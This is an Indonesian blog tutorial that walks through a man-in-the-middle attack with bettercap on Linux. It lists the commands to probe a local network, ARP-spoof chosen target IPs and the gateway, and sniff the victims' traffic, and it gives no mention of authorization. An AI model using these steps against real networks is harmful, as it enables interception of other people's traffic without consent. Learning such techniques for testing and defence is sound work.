---
title: Tutorial Sniffing Dengan Bettercap Dilinux
date: '2021-03-02T06:43:28+07:00'
lastmod: '2021-03-02T06:43:28+07:00'
url: /tutorial-sniffing-dengan-bettercap-dilinux/
author: Ali Akbar
categories:
- Hacking
- Hacking Tools
- Kali Linux
- MITM
- Network
- Sniffing/Spoofing
tags: []
description: Sebelum itu akan saya jelaskan dulu apa itu sniffing,arp spoofing dan apa itu bettercap? Simplenya gini sniffing adalah…
wp_id: 3016
cover:
  image: bettercap.jpg
  alt: Tutorial Sniffing Dengan Bettercap Dilinux
  relative: true
---

Sebelum itu akan saya jelaskan dulu apa itu sniffing,arp spoofing dan apa itu bettercap?

Simplenya gini sniffing adalah proses menangkap dan memantau paket data yang dilewatkan melalui jaringan. Ini digunakan untuk menangkap traffic data korban dan ARP Spoofing adalah jenis serangan yang dimana penyerang mengirimkan pesan ARP (Address Resolution Protocol) palsu melalui LAN (Lokal Area Network) atau jaringan lokal. sedangkan  bettercap adalah tools yang digunakan untuk melakukan berbagai serangan MITM (Man In The Middle) pada jaringan.

okay langsung aja kita ketutorialnya 😀

pastikan kita sudah terhubung kejaringan maupun itu wifi atau ethernet

nah selanjutnya masukan perintah untuk memilih interface,disini saya menggunakan wifi

atau teman teman bisa mengetikan perintah **ifconfig** untuk melihat interface yang digunakan

lalu ketikan perintah

```
bettercap  -iface wlan0



dan untuk menampilkan perangkat yang terhubung kejaringan ketikan perintah

```

```
net.show



nah,untuk melihat modul apa saja yang sedang berjalan silakan ketikan perintah

help



selanjutnya kita kirimkan paket probe kesetiap ip dan subnet 
agar modul net.recon dan dengan mudah mendeteksinya

```

```
net.probe on



nah sekarang kita aktifkan modul untuk menyerang target dan gateway nya,dengan memasukan perintah

```

```
set arp.spoof.fullduplex true



sekarang kita masukan target yang akan kita sniff
jika teman teman ingin memasukan multi ip,bisa menggunakan tanda koma ","
misalnya 192.168.43.22,192.168.43.23

```

```
set arp.spoof.targets 192.168.43.2 (Ip target yang saya gunakan)



lalu kita akan mulai spoof arp

```

```
set arp.spoof on



nah kita akan mengaktifkan modul sniff.local untuk melakukan MITM agar semua paket dapat tercapture

```

```
set net.sniff.local true



nah setelah semua modul diaktifkan saatnya kita lakukan sniffing

```

```
net.sniff on



nah untuk tutorialnya sampai sini aja yah,maaf kalo ada salah kata
jika ada yang ingin ditannyakan silakan ketik pada kolom komentar dibawah
```
